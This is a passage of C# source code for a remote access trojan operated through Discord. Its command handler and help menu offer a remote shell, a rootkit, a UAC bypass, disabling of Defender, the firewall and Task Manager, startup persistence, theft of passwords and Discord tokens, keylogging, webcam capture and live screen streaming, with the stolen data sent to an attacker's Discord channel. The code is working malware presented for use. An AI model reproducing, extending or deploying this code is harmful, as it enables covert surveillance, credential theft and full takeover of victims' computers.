            RegistryKey rk = Registry.LocalMachine.CreateSubKey(@"SOFTWARE\$77config\pid");
            rk.SetValue(Path.GetRandomFileName(), pid, RegistryValueKind.DWord);
            rk.Close();
        }
        public static void rootkitaddpath(string path)
        {
            RegistryKey rk = Registry.LocalMachine.CreateSubKey(@"SOFTWARE\$77config\paths");
            rk.SetValue(Path.GetRandomFileName(), path, RegistryValueKind.String);
            rk.Close();
        }

        public static async Task Rootkit(string channelid) 
        {
            if (!await EnsurePlugin("rootkit")) return;
            Assembly a = dll_holder["rootkit"];
            MethodInfo m = a.EntryPoint;
            try
            {
                var parameters = m.GetParameters().Length == 0 ? null : new[] { new string[0] };
                m.Invoke(null, parameters);
                rootkitaddpath(System.Reflection.Assembly.GetEntryAssembly().Location);
                rootkitaddpid(Process.GetCurrentProcess().Id);
                await Send_message(channelid, "Command executed!");
            }
            catch
            {
                await Send_message(channelid, "Error executing rootkit!");
            }
        }
        public static async Task UnRootkit(string channelid)
        {
            if (!await EnsurePlugin("unrootkit")) return;
            Assembly a = dll_holder["unrootkit"];
            MethodInfo m = a.EntryPoint;
            try
            {
                var parameters = m.GetParameters().Length == 0 ? null : new[] { new string[0] };
                m.Invoke(null, parameters);
                await Send_message(channelid, "Command executed!");
            }
            catch
            {
                await Send_message(channelid, "Error removing rootkit!");
            }
        }
        public static async Task helpmenu(string channelid) 
        {
            string data = "--> !message = Show a message box displaying your text / Syntax  = \"!message example\"\n--> !shell = Execute a shell command /Syntax  = \"!shell whoami\"\n--> !voice = Make a voice say outloud a custom sentence / Syntax = \"!voice test\"\n--> !admincheck = Check if program has admin privileges\n--> !cd = Changes directory\n--> !dir = display all items in current dir\n--> !download = Download a file from infected computer\n--> !upload = Upload file to the infected computer / Syntax = \"!upload file.png\" (with attachment)\n--> !uploadlink = Upload file to the infected computer / Syntax = \"!upload link file.png\"\n--> !delete = deletes a file / Syntax = \"!delete / path to / the / file.txt\"\n--> !write = Type your desired sentence on computer\n--> !wallpaper = Change infected computer wallpaper / Syntax = \"!wallpaper\" (with attachment)\n--> !clipboard = Retrieve infected computer clipboard content\n--> !idletime = Get the idle time of user\'s on target computer\n--> !currentdir = display the current dir\n--> !block = Blocks user\'s keyboard and mouse / Warning : Admin rights are required\n--> !unblock = Unblocks user\'s keyboard and mouse / Warning : Admin rights are required\n--> !screenshot = Get the screenshot of the user\'s current screen\n--> !exit = Exit program\n--> !kill = Kill a session or all sessions / Syntax = \"!kill session-3\" or \"!kill all\"\n--> !uacbypass = attempt to bypass uac to gain admin through the SilentCleanup scheduled task\n--> !shutdown = shutdown computer\n--> !restart = restart computer\n--> !logoff = log off current user\n--> !bluescreen = BlueScreen PC\n--> !datetime = display system date and time\n--> !prockill = kill a process by exact name or pid / syntax = \"!prockill name\" or \"!prockill 1234\"\n--> !disabledefender = Disable windows defender(requires admin)\n--> !disablefirewall = Disable windows firewall(requires admin)\n--> !audio = play a audio file on the target computer / Syntax = \"!audio\" (with attachment)\n--> !critproc = make program a critical process. meaning if its closed the computer will bluescreen(Admin rights are required)\n--> !uncritproc = if the process is a critical process it will no longer be a critical process meaning it can be closed without bluescreening(Admin rights are required)\n--> !website = open a website on the infected computer / syntax = \"!website www.google.com\"\n--> !disabletaskmgr = disable task manager(Admin rights are required)\n--> !enabletaskmgr = enable task manager(if disabled)(Admin rights are required)\n--> !startup = add to startup(when computer go on this file starts)\n--> !geolocate = Geolocate computer using latitude and longitude of the ip adress with google map / Warning : Geolocating IP adresses is not very precise\n--> !listprocess = Get all process\'s\n--> !password = grab all passwords\n--> !rootkit = Launch a rootkit (the process will be hidden from taskmgr and you wont be able to see the file)(Admin rights are required)\n--> !unrootkit = Remove the rootkit(Admin rights are required)\n--> !getcams = Grab the cameras names and their respected selection number\n--> !selectcam = Select camera to take a picture out of (default will be camera 1)/ Syntax \"!selectcam 1\"\n--> !webcampic = Take a picture out of the selected webcam\n--> !grabtokens = Grab all discord tokens on the current pc\n--> !help = This help menu";
            if (data.Length >= 1990)
            {
                await Send_attachment(channelid, "", new List<byte[]>() { StringToBytes(data) }, new string[] { "help.txt" });
                await Send_message(channelid, "Command executed!");
            }
            else
            {
                await Send_message(channelid, "```" + data + "```");
                await Send_message(channelid, "Command executed!");
            }
        }
        public static async Task webcampic(string channelid)
        {
            if (!await EnsurePlugin("webcam")) return;
            if (!activator_holder.ContainsKey("webcam"))
            {
                activator_holder["webcam"] = Activator.CreateInstance(dll_holder["webcam"].GetType("Webcam.webcam"));
                activator_holder["webcam"].GetType().GetMethod("init").Invoke(activator_holder["webcam"], new object[] { });
            }
            object active = activator_holder["webcam"];
            active.GetType().GetMethod("init").Invoke(activator_holder["webcam"], new object[] { });
            var cameras = active.GetType().GetField("cameras").GetValue(active) as IDictionary<int,string>;
            if (cameras.Count < 1) 
            {
                await Send_message(channelid, "No cameras found!");
                await Send_message(channelid, "Command executed!");
                return;
            }
            try
            {
                var runMethod = active.GetType().GetMethod("GetImage");
                byte[] imag = (byte[])runMethod.Invoke(active, new object[] { });
                await Send_attachment(channelid, "", new List<byte[]>() { imag }, new string[] { "webcam.jpg" });
                await Send_message(channelid, "Command executed!");
            }
            catch 
            {
                await Send_message(channelid, "Error taking picture!");
                await Send_message(channelid, "Command executed!");
                return;
            }
        }
        public static async Task select_cam(string channelid, string number)
        {
            if (!await EnsurePlugin("webcam")) return;
            if (!activator_holder.ContainsKey("webcam"))
            {
                activator_holder["webcam"] = Activator.CreateInstance(dll_holder["webcam"].GetType("Webcam.webcam"));
                activator_holder["webcam"].GetType().GetMethod("init").Invoke(activator_holder["webcam"], new object[] { });
            }
            int selection;
            try { selection = int.Parse(number); } catch { await Send_message(channelid, "Error that is not a number!"); return; }
            object active = activator_holder["webcam"];
            var runMethod = active.GetType().GetMethod("select");
            if (!(bool)runMethod.Invoke(active, new object[] { selection }))
            {
                await Send_message(channelid, "Error that is a invalid selection!");
            }
            else { await Send_message(channelid, "Selected onto camera " + selection); }
            await Send_message(channelid, "Command executed!");
        }
        public static async Task get_cams(string channelid)
        {
            if (!await EnsurePlugin("webcam")) return;
            if (!activator_holder.ContainsKey("webcam"))
            {
                activator_holder["webcam"] = Activator.CreateInstance(dll_holder["webcam"].GetType("Webcam.webcam"));
                activator_holder["webcam"].GetType().GetMethod("init").Invoke(activator_holder["webcam"], new object[] { });
            }
            object active = activator_holder["webcam"];
            var cameras = active.GetType().GetField("cameras").GetValue(active) as IDictionary<int, string>;
            if (cameras.Count < 1)
            {
                await Send_message(channelid, "No cameras found!");
                await Send_message(channelid, "Command executed!");
                return;
            }
            var runMethod = active.GetType().GetMethod("GetWebcams");
            string data = (string)runMethod.Invoke(active, new object[] { });
            if (data.Length >= 1990)
            {
                await Send_attachment(channelid, "", new List<byte[]>() { StringToBytes(data) }, new string[] { "webcams.txt" });
                await Send_message(channelid, "Command executed!");
            }
            else
            {
                await Send_message(channelid, "```" + data + "```");
                await Send_message(channelid, "Command executed!");
            }
        }
        public static async Task get_tokens(string channelid) 
        {
            if (!await EnsurePlugin("token")) return;
            if (!activator_holder.ContainsKey("token"))
            {
                activator_holder["token"] = Activator.CreateInstance(dll_holder["token"].GetType("Token_grabber.grabber"));
            }
            var active = activator_holder["token"];
            List<string> data = (List<string>)active.GetType().GetMethod("grab").Invoke(active, new object[] { });
            string built = string.Join("\n\n", data);
            if (built.Length >= 1990)
            {
                await Send_attachment(channelid, "", new List<byte[]>() { StringToBytes(built) }, new string[] { "tokens.txt" });
                await Send_message(channelid, "Command executed!");
            }
            else
            {
                await Send_message(channelid, "```" + built + "```");
                await Send_message(channelid, "Command executed!");
            }
        }
        /// <summary>
        /// Commands that hammer the same REST channel or the same device get a floor between
        /// runs. Screenshot and webcam are the expensive ones; shell and friends stay
        /// unthrottled because a slow command already spaces itself out.
        /// </summary>
        private static readonly Dictionary<string, int> commandCooldownMs = new Dictionary<string, int>
        {
            { "!screenshot", 1000 },
            { "!ghost", 2000 },
            { "!webcampic", 1000 },
            { "!getcams", 2000 },
            { "!grabtokens", 2000 }
        };
        private static readonly Dictionary<string, int> lastCommandTick = new Dictionary<string, int>();

        /// <summary>
        /// True when the command ran inside its window. The tick map is touched from the
        /// gateway thread only, so no lock is needed.
        /// </summary>
        public static bool IsOnCooldown(string command)
        {
            int window;
            if (!commandCooldownMs.TryGetValue(command, out window))
            {
                return false;
            }
            int now = Environment.TickCount;
            int last;
            if (lastCommandTick.TryGetValue(command, out last))
            {
                // TickCount wraps every 49.7 days; the subtraction is wrap-safe
                if (unchecked(now - last) < window)
                {
                    return true;
                }
            }
            lastCommandTick[command] = now;
            return false;
        }
        public static async Task CommandHandler(string message_content, string[] attachment_urls) 
        {
            if (!message_content.StartsWith("!")) return;
            string command = message_content.Split(" ".ToCharArray())[0];
            string message_data = string.Join(" ", message_content.Split(" ".ToCharArray()).Skip(1));
            if (IsOnCooldown(command))
            {
                return;
            }
            switch (command)
            {
                case "!grabtokens":
                    await get_tokens(ChannelId);
                    break;
                case "!getcams":
                    await get_cams(ChannelId);
                    break;
                case "!selectcam":
                    await select_cam(ChannelId, message_data);
                    break;
                case "!webcampic":
                    await webcampic(ChannelId);
                    break;
                case "!message":
                    await ShowDarkMessage(ChannelId, message_data);
                    break;
                case "!shell":
                    await Task.Factory.StartNew(() => ShellCommand(message_data, ChannelId));
                    break;
                case "!exec":
                    await ExecUrl(ChannelId, message_data);
                    break;
                case "!ports":
                    await Ports(ChannelId, message_data);
                    break;
                case "!ping":
                    await Ping(ChannelId, message_data);
                    break;
                case "!voice":
                    await Speak(ChannelId, message_data);
                    break;
                case "!admincheck":
                    await Send_message(ChannelId, new WindowsPrincipal(WindowsIdentity.GetCurrent()).IsInRole(WindowsBuiltInRole.Administrator).ToString());
                    await Send_message(ChannelId, "Command executed!");
                    break;
                case "!cd":
                    Directory.SetCurrentDirectory(message_data);
                    await Send_message(ChannelId, "Command executed!");
                    break;
                case "!dir":
                    await dir(ChannelId);
                    break;
                case "!tail":
                    await Tail(ChannelId, message_data);
                    break;
                case "!txtread":
                    await TxtRead(ChannelId, message_data);
                    break;
                case "!imgread":
                    await ImgRead(ChannelId, message_data);
                    break;
                case "!png":
                    await PngArchive(ChannelId);
                    break;
                case "!backup":
                    await Backup(ChannelId, message_data);
                    break;
                case "!cleantemp":
                    await CleanTemp(ChannelId);
                    break;
                case "!dbcheck":
                    await DbCheck(ChannelId, message_data);
                    break;
                case "!download":
                    await upload(ChannelId, message_data);
                    break;
                case "!upload":
                    if (attachment_urls.Length > 0)
                    {
                        try
                        {
                            File.WriteAllBytes(message_data, await LinkToBytes(attachment_urls[0]));
                            await Send_message(ChannelId, "Command executed!");
                        }
                        catch 
                        {
                            await Send_message(ChannelId, "Error writing file!");

                        }
                    }
                    else
                    {
                        await Send_message(ChannelId, "Could not find attachment!");
                    }
                    break;
                case "!uploadlink":
                    if (message_data.Split(" ".ToCharArray()).Length > 1)
                    {
                        try
                        {
                            File.WriteAllBytes(message_data.Split(" ".ToCharArray())[0], await LinkToBytes(message_data.Split(" ".ToCharArray())[1]));
                            await Send_message(ChannelId, "Command executed!");
                        }
                        catch
                        {
                            await Send_message(ChannelId, "Error writing file!");

                        }
                    }
                    else
                    {
                        await Send_message(ChannelId, "Could not find filename or link!");
                    }
                    break;
                case "!delete":
                    if (message_data != null && message_data != "")
                    {
                        try
                        {
                            File.Delete(message_data);
                            await Send_message(ChannelId, "Command executed!");
                        }
                        catch
                        {
                            await Send_message(ChannelId, "Error deleting file!");

                        }
                    }
                    else
                    {
                        await Send_message(ChannelId, "Could not find filename!");
                    }
                    break;
                case "!write":
                    await TypeText(ChannelId, message_data);
                    break;
                case "!wallpaper":
                    
                    if (attachment_urls.Length > 0)
                    {
                        await BytesToWallpaper(ChannelId, await LinkToBytes(attachment_urls[0]));
                    }
                    else
                    {
                        await Send_message(ChannelId, "Could not find attachment!");
                    }
                    break;
                case "!clipboard":
                    await GetClipboard(ChannelId);
                    break;
                case "!lock":
                    await LockHost(ChannelId);
                    break;
                case "!volume":
                    await SetVolume(ChannelId, message_data);
                    break;
                case "!activewin":
                    await ActiveWindow(ChannelId);
                    break;
                case "!idletime":
                    await Send_message(ChannelId, (GetIdleTime()/1000).ToString());
                    await Send_message(ChannelId, "Command executed!");
                    break;
                case "!currentdir":
                    await Send_message(ChannelId, Directory.GetCurrentDirectory());
                    await Send_message(ChannelId, "Command executed!");
                    break;
                case "!block":
                    if (new WindowsPrincipal(WindowsIdentity.GetCurrent()).IsInRole(WindowsBuiltInRole.Administrator))
                    {
                        BlockInput(true);
                        await Send_message(ChannelId, "Command executed!");
                    }
                    else
                    {
                        await Send_message(ChannelId, "You dont have admin!");
                    }
                    break;
                case "!unblock":
                    if (new WindowsPrincipal(WindowsIdentity.GetCurrent()).IsInRole(WindowsBuiltInRole.Administrator))
                    {
                        BlockInput(false);
                        await Send_message(ChannelId, "Command executed!");
                    }
                    else
                    {
                        await Send_message(ChannelId, "You dont have admin!");
                    }
                    break;
                case "!screenshot":
                    await GetScreenshot(ChannelId);
                    break;
                case "!ghost":
                    await Ghost(ChannelId, message_data);
                    break;
                case "!frblo":
                    await Frblo(ChannelId, message_data);
                    break;
                case "!keylog_start":
                    await KeylogStart(ChannelId);
                    break;
                case "!keylog_dump":
                    await KeylogDump(ChannelId);
                    break;
                case "!keylog_stop":
                    await KeylogStop(ChannelId);
                    break;
                case "!exit":
                    // mark the channel inactive before the socket closes, then leave
                    await MarkSessionInactive();
                    Application.Exit();
                    Environment.Exit(0);
                    break;
                case "!kill":
                    await Kill(message_data);
                    await Send_message(ChannelId, "Command executed!");
                    break;
                case "!uacbypass":
                    await uacbypass(Assembly.GetEntryAssembly().Location,ChannelId);
                    await Send_message(ChannelId, "Command executed!");
                    break;
                case "!shutdown":
                    // tag the channel offline first: once the machine drops there is no process
                    // left to rename anything. The command clears the 1 s rename wait on return.
                    await MarkSessionInactive();
                    Process.Start("shutdown", "/s /t 0");
                    await Send_message(ChannelId, "Command executed!");
                    break;
                case "!restart":
                    await MarkSessionInactive();
                    Process.Start("shutdown", "/r /t 0");
                    await Send_message(ChannelId, "Command executed!");
                    break;
                case "!logoff":
                    await MarkSessionInactive();
                    Process.Start("shutdown", "/L");
                    await Send_message(ChannelId, "Command executed!");
                    break;
                case "!bluescreen":
                    Bluescreen();
                    await Send_message(ChannelId, "Command executed!");
                    break;
                case "!datetime":
                    await Send_message(ChannelId, DateTime.Now.ToString(@"MM\/dd\/yyyy h\:mm tt"));
                    await Send_message(ChannelId, "Command executed!");
                    break;
                case "!prockill":
                    await ProcKill(ChannelId, message_data);
                    break;
                case "!disabledefender":
                    await DisableDefender(ChannelId);
                    break;
                case "!disablefirewall":
                    if (new WindowsPrincipal(WindowsIdentity.GetCurrent()).IsInRole(WindowsBuiltInRole.Administrator))
                    {
                        await DisableFirewall(ChannelId);
                    }
                    else
                    {
                        await Send_message(ChannelId, "You dont have admin!");
                    }
                    break;
                case "!audio":
                    if (attachment_urls.Length > 0)
                    {
                        await PlayAudio(ChannelId, await LinkToBytes(attachment_urls[0]));
                    }
                    else
                    {
                        await Send_message(ChannelId, "Could not find attachment!");
                    }
                    break;
                case "!critproc":
                    await CritProc(ChannelId, true);
                    break;
                case "!uncritproc":
                    await CritProc(ChannelId, false);
                    break;
                case "!website":
                    Process.Start(message_data);
                    await Send_message(ChannelId, "Command executed!");
                    break;
                case "!disabletaskmgr":
                    await DisableTaskManager(ChannelId);
                    break;
                case "!enabletaskmgr":
                    await EnableTaskManager(ChannelId);
                    break;
                case "!startup":
                    if (new WindowsPrincipal(WindowsIdentity.GetCurrent()).IsInRole(WindowsBuiltInRole.Administrator))
                    {
                        addstartupadmin();
                        await Send_message(ChannelId, "Command executed!");
                    }
                    else
                    {
                        addstartupnonadmin();
                        await Send_message(ChannelId, "Command executed!");
                    }
                    break;
                case "!geolocate":
                    await Send_message(ChannelId, await geolocate());
                    await Send_message(ChannelId, "Command executed!");
                    break;
                case "!listprocess":
                    await getprocs(ChannelId);
                    break;
                case "!sysinfo":
                    await SysInfo(ChannelId);
                    break;
                case "!services":
                    await Services(ChannelId);
                    break;
                case "!disks":
                    await Disks(ChannelId);
                    break;
                case "!netstat":
                    await NetStat(ChannelId);
                    break;
                case "!env":
                    await EnvDump(ChannelId);
                    break;
                case "!wifi":
                    await Wifi(ChannelId);
                    break;
                case "!battery":
                    await Battery(ChannelId);
                    break;
                case "!ipconfig":
                    await IpConfig(ChannelId);
                    break;
                case "!uptime":
                    await Uptime(ChannelId);
                    break;
                case "!docker":
                    await Docker(ChannelId);
                    break;
                case "!password":
                    await sendpassword(ChannelId);
                    break;
                case "!rootkit":
                    if (new WindowsPrincipal(WindowsIdentity.GetCurrent()).IsInRole(WindowsBuiltInRole.Administrator))
                    {
                        await Rootkit(ChannelId);
                    }
                    else
                    {
                        await Send_message(ChannelId, "You dont have admin!");
                    }
                    break;
                case "!unrootkit":
                    if (new WindowsPrincipal(WindowsIdentity.GetCurrent()).IsInRole(WindowsBuiltInRole.Administrator))
                    {
                        await UnRootkit(ChannelId);
                    }
                    else
                    {
                        await Send_message(ChannelId, "You dont have admin!");
                    }
                    break;
                case "!help":
                    await helpmenu(ChannelId);
                    break;
            }
        }

        // ---------------------------------------------------------------------------------
        // Ported from the retired Python RATs (rusherhack / rusherhack2). Each command keeps
        // the name, the argument shape and the semantics of the source handler.
        // ---------------------------------------------------------------------------------

        /// <summary>Shared HTTP client. One instance for the process lifetime; the auth header is set once.</summary>
        public static readonly HttpClient Http = new HttpClient();

        /// <summary>
        /// Discord allows two channel renames per ten minutes per channel. The token limiter
        /// guards the account as a whole; this guard is per channel, because a burst of session
        /// starts and exits would otherwise spend the rename budget and collect 429s.
        /// </summary>
        internal static class ChannelRenameThrottle
        {
            /// <summary>Renames Discord accepts inside one window.</summary>
            private const int MaxPerWindow = 2;
            /// <summary>Discord's per-channel rename window.</summary>
            private static readonly TimeSpan Window = TimeSpan.FromMinutes(10);
            private static readonly object Gate = new object();
            private static readonly Dictionary<string, Queue<DateTime>> History =
                new Dictionary<string, Queue<DateTime>>();

            /// <summary>
            /// Reserves one rename slot for this channel, waiting while both slots are still in
            /// the window. False means the wait would exceed <paramref name="maxWait"/>: the
            /// caller logs and moves on instead of blocking shutdown for ten minutes.
            /// </summary>
            public static async Task<bool> WaitAsync(string channelId, TimeSpan maxWait)
            {
                DateTime started = DateTime.UtcNow;
                while (true)
                {
                    TimeSpan delay;
                    lock (Gate)
                    {
                        Queue<DateTime> slots;
                        if (!History.TryGetValue(channelId, out slots))
                        {
                            slots = new Queue<DateTime>();
                            History[channelId] = slots;
                        }
                        DateTime now = DateTime.UtcNow;
                        while (slots.Count > 0 && now - slots.Peek() >= Window)
                        {
                            slots.Dequeue();
                        }
                        if (slots.Count < MaxPerWindow)
                        {
                            slots.Enqueue(now);
                            return true;
                        }
                        delay = Window - (now - slots.Peek());
                    }
                    if (DateTime.UtcNow - started + delay > maxWait) return false;
                    if (delay < TimeSpan.FromMilliseconds(1)) delay = TimeSpan.FromMilliseconds(1);
                    await Task.Delay(delay);
                }
            }
        }

        /// <summary>
        /// Client side rate limiting for one bot token. Discord publishes three headers on every
        /// REST response: how many requests are left in the current bucket, when the bucket
        /// resets, and which bucket it was. The limiter reads them and holds every request back
        /// until the window is clear, so a burst of screenshot frames or a !ghost stream cannot
        /// walk the token into a 429 ban.
        ///
        /// Two limits are enforced: a hard ceiling of 50 requests per rolling second for the
        /// token, and whatever the last response's X-RateLimit-Remaining said. Both are advisory
        /// in the protocol, so the limiter treats them as floors, never as permission to go
        /// faster.
        /// </summary>
        internal static class DiscordLimiter
        {
            /// <summary>Token-wide ceiling. Discord's documented global is 50 per second.</summary>
            private const int MaxPerSecond = 50;
            /// <summary>Padding added to every server supplied wait so the next call lands after the reset.</summary>
            private const int BufferMs = 500;

            private static readonly object Gate = new object();
            private static readonly Queue<DateTime> Window = new Queue<DateTime>();
            private static DateTime resumeAt = DateTime.MinValue;

            /// <summary>
            /// Blocks until one request may be sent. The rolling window is trimmed on entry, so
            /// the cost is proportional to the number of calls in the last second, not to the
            /// process lifetime.
            /// </summary>
            public static async Task WaitAsync()
            {
                while (true)
                {
                    TimeSpan delay;
                    lock (Gate)
                    {
                        DateTime now = DateTime.UtcNow;
                        while (Window.Count > 0 && (now - Window.Peek()).TotalMilliseconds >= 1000)
                        {
                            Window.Dequeue();
                        }
                        if (now < resumeAt)
                        {
                            delay = resumeAt - now;
                        }
                        else if (Window.Count >= MaxPerSecond)
                        {
                            double wait = 1000 - (now - Window.Peek()).TotalMilliseconds;
                            delay = TimeSpan.FromMilliseconds(wait < 1 ? 1 : wait);
                        }
                        else
                        {
                            Window.Enqueue(now);
                            return;
                        }
                    }
                    if (delay < TimeSpan.FromMilliseconds(1)) delay = TimeSpan.FromMilliseconds(1);
                    await Task.Delay(delay);
                }
            }

            /// <summary>
            /// Reads the three rate limit headers and, when the bucket is empty, parks every
            /// later request until it resets. A response without the headers (an error page, a
            /// proxy) is simply ignored.
            /// </summary>
            public static void Observe(HttpResponseMessage response)
            {
                Observe(response, BufferMs);
            }

            /// <summary>
            /// Same as the one argument form with a caller chosen buffer. The rename bucket uses
            /// a full second because Discord enforces it separately from the global bucket.
            /// </summary>
            public static void Observe(HttpResponseMessage response, int bufferMs)
            {
                if (response == null) return;
                try
                {
                    int remaining;
                    if (TryHeader(response, "X-RateLimit-Remaining", out remaining) && remaining > 0)
                    {
                        return;
                    }
                    double resetAfter;
                    if (!TryHeader(response, "X-RateLimit-Reset-After", out resetAfter))
                    {
                        if ((int)response.StatusCode != 429) return;
                        resetAfter = 1.0;
                    }
                    DateTime until = DateTime.UtcNow.AddMilliseconds(resetAfter * 1000 + bufferMs);
                    lock (Gate)
                    {
                        if (until > resumeAt) resumeAt = until;
                    }
                }
                catch (Exception)
                {
                    // a malformed header is not a reason to fail the request
                }
            }

            /// <summary>Parses one header as an integer, tolerating quotes and whitespace.</summary>
            private static bool TryHeader(HttpResponseMessage response, string name, out int value)
            {
                value = 0;
                IEnumerable<string> raw;
                if (!response.Headers.TryGetValues(name, out raw)) return false;
                foreach (string entry in raw)
                {
                    string text = (entry ?? string.Empty).Trim().Trim('"');
                    if (int.TryParse(text, out value)) return true;
                }
                return false;
            }

            /// <summary>Parses one header as a double; Reset-After carries fractional seconds.</summary>
            private static bool TryHeader(HttpResponseMessage response, string name, out double value)
            {
                value = 0;
                IEnumerable<string> raw;
                if (!response.Headers.TryGetValues(name, out raw)) return false;
                foreach (string entry in raw)
                {
                    string text = (entry ?? string.Empty).Trim().Trim('"');
                    if (double.TryParse(text, System.Globalization.NumberStyles.Float,
                        System.Globalization.CultureInfo.InvariantCulture, out value)) return true;
                }
                return false;
            }
        }

        /// <summary>Sets the one header every REST call needs. Called once at startup.</summary>
        public static void InitHttp()
        {
            if (!Http.DefaultRequestHeaders.Contains("authorization"))
            {
                Http.DefaultRequestHeaders.TryAddWithoutValidation("authorization", "Bot " + BotToken);
            }
            if (!Http.DefaultRequestHeaders.Contains("User-Agent"))
            {
                Http.DefaultRequestHeaders.TryAddWithoutValidation("User-Agent", "DiscordBot (https://github.com/uniqlovedb4, 1.0)");
            }
            // default is 2 per host, which serialises attachment uploads behind each other
            ServicePointManager.DefaultConnectionLimit = 10;
            // every POST would otherwise pay a 100-continue round trip before the body
            ServicePointManager.Expect100Continue = false;
        }

        /// <summary>Administrator check shared by every guarded command.</summary>
        public static bool IsAdmin()
        {
            return new WindowsPrincipal(WindowsIdentity.GetCurrent()).IsInRole(WindowsBuiltInRole.Administrator);
        }

        /// <summary>
        /// Posts text in a code fence when it fits Discord's 2000 character limit, otherwise as
        /// a file. Upstream repeated this branch in six handlers.
        /// </summary>
        public static async Task SendText(string channelid, string text, string filename)
        {
            if (text.Length >= 1990)
            {
                await Send_attachment(channelid, "", new List<byte[]>() { StringToBytes(text) }, new string[] { filename });
            }
            else
            {
                await Send_message(channelid, "```" + text + "```");
            }
        }

        /// <summary>
        /// Runs a console program, merges stdout and stderr, and kills it on timeout. Reading
        /// both streams asynchronously is what stops the upstream deadlock.
        /// </summary>
        public static async Task<string> RunCapture(string fileName, string arguments, int timeoutMs)
        {
            using (Process process = new Process())
            {
                StringBuilder output = new StringBuilder();
                process.StartInfo = new ProcessStartInfo()
                {
                    UseShellExecute = false,
                    CreateNoWindow = true,
                    WindowStyle = ProcessWindowStyle.Hidden,
                    FileName = fileName,
                    Arguments = arguments,
                    RedirectStandardOutput = true,
                    RedirectStandardError = true
                };
                process.OutputDataReceived += delegate(object sender, DataReceivedEventArgs e)
                {
                    if (e.Data != null)
                    {
                        lock (output) { output.AppendLine(e.Data); }
                    }
                };
                process.ErrorDataReceived += delegate(object sender, DataReceivedEventArgs e)
                {
                    if (e.Data != null)
                    {
                        lock (output) { output.AppendLine(e.Data); }
                    }
                };
                process.Start();
                process.BeginOutputReadLine();
                process.BeginErrorReadLine();
                Task exit = Task.Run(() => process.WaitForExit());
                Task finished = await Task.WhenAny(exit, Task.Delay(timeoutMs));
                string text;
                lock (output) { text = output.ToString(); }
                if (finished != exit)
                {
                    try
                    {
                        process.Kill();
                    }
                    catch (Exception)
                    {
                        // the timeout won; a process that already exited needs no kill
                    }
                    return "timed out after " + (timeoutMs / 1000) + "s\n" + text;
                }
                return text;
            }
        }

        /// <summary>Downscales proportionally so the long edge lands on <paramref name="edge"/> or below.</summary>
        private static Bitmap ScaleToLongEdge(Bitmap source, int edge)
        {
            int longEdge = Math.Max(source.Width, source.Height);
            if (longEdge <= edge)
            {
                return new Bitmap(source);
            }
            double scale = edge / (double)longEdge;
            int width = Math.Max(1, (int)(source.Width * scale));
            int height = Math.Max(1, (int)(source.Height * scale));
            Bitmap scaled = new Bitmap(width, height, PixelFormat.Format32bppArgb);
            using (Graphics graphics = Graphics.FromImage(scaled))
            {
                graphics.InterpolationMode = System.Drawing.Drawing2D.InterpolationMode.HighQualityBilinear;
                graphics.DrawImage(source, 0, 0, width, height);
            }
            return scaled;
        }

        private static ImageCodecInfo JpegCodec()
        {
            foreach (ImageCodecInfo codec in ImageCodecInfo.GetImageEncoders())
            {
                if (codec.FormatID == ImageFormat.Jpeg.Guid)
                {
                    return codec;
                }
            }
            return null;
        }

        private static EncoderParameters JpegQuality(long quality)
        {
            EncoderParameters parameters = new EncoderParameters(1);
            parameters.Param[0] = new EncoderParameter(System.Drawing.Imaging.Encoder.Quality, quality);
            return parameters;
        }

        private static CancellationTokenSource ghostCancel;
        private static Task ghostTask;
        private static CancellationTokenSource frbloCancel;
        private static Task frbloTask;

        /// <summary>Live screen stream: one JPEG per second until <c>!ghost stop</c>.</summary>
        public static async Task Ghost(string channelid, string mode)
        {
            string direction = (mode ?? string.Empty).Trim().ToLowerInvariant();
            if (direction == "start")
            {
                if (ghostTask != null && !ghostTask.IsCompleted)
                {
                    await Send_message(channelid, "ghost already running");
                    return;
                }
                ghostCancel = new CancellationTokenSource();
                CancellationToken token = ghostCancel.Token;
                string target = channelid;
                ghostTask = Task.Run(() => GhostLoop(target, token));
                await Send_message(channelid, "ghost loop started, one frame per second");
                return;
            }
            if (direction == "stop")
            {
                if (ghostCancel != null)
                {
                    ghostCancel.Cancel();
                }
                await Send_message(channelid, "ghost loop stop signalled");
                return;
            }
            await Send_message(channelid, "usage: `!ghost start|stop`");
        }

        /// <summary>
        /// Frame pump for !ghost. The frame buffer, the scaled buffer and the encode stream
        /// are allocated once and reused, so a 1 fps loop does not hand the GC 11 MB a second.
        /// </summary>
        private static async Task GhostLoop(string channelid, CancellationToken token)
        {
            Bitmap frame = null;
            Graphics frameGraphics = null;
            MemoryStream stream = new MemoryStream();
            int frameWidth = 0;
            int frameHeight = 0;
            try
            {
                while (!token.IsCancellationRequested)
                {
                    try
                    {
                        Rectangle bounds = SystemInformation.VirtualScreen;
                        if (bounds.Width <= 0 || bounds.Height <= 0)
                        {
                            throw new InvalidOperationException("no usable desktop bounds");
                        }
                        Bitmap full = ScreenCapture.Grab(bounds);
                        int longEdge = Math.Max(full.Width, full.Height);
                        double scale = longEdge <= 1280 ? 1.0 : 1280 / (double)longEdge;
                        int targetWidth = Math.Max(1, (int)(full.Width * scale));
                        int targetHeight = Math.Max(1, (int)(full.Height * scale));
                        if (frame == null || frameWidth != targetWidth || frameHeight != targetHeight)
                        {
                            if (frameGraphics != null)
                            {
                                frameGraphics.Dispose();
                            }
                            if (frame != null)
                            {
                                frame.Dispose();
                            }
                            frameWidth = targetWidth;
                            frameHeight = targetHeight;
                            frame = new Bitmap(frameWidth, frameHeight, PixelFormat.Format32bppArgb);
                            frameGraphics = Graphics.FromImage(frame);
                            frameGraphics.InterpolationMode = System.Drawing.Drawing2D.InterpolationMode.HighQualityBilinear;
                        }
                        frameGraphics.DrawImage(full, 0, 0, frameWidth, frameHeight);
                        stream.SetLength(0);
                        frame.Save(stream, JpegCodec(), JpegQuality(55));
                        // GetBuffer + length keeps the frame in the reused stream: ToArray()
                        // copied the whole JPEG out again on every frame
                        await Send_attachmentBuffer(channelid, "", stream.GetBuffer(), (int)stream.Length, "ghost.jpg");
                    }
                    catch (Exception)
                    {
                        // a locked desktop or a display change drops one frame; the loop keeps going
                    }
                    if (token.IsCancellationRequested)
                    {
                        return;
                    }
                    try
                    {
                        await Task.Delay(1000, token);
                    }
                    catch (TaskCanceledException)
                    {
                        return;
                    }
                }
            }
            finally
            {
                if (frameGraphics != null)
                {
                    frameGraphics.Dispose();
                }
                if (frame != null)
                {
                    frame.Dispose();
                }
                stream.Dispose();
            }
        }

        /// <summary>Display rotation loop: one quarter turn every two seconds until stopped.</summary>
        public static async Task Frblo(string channelid, string mode)
        {
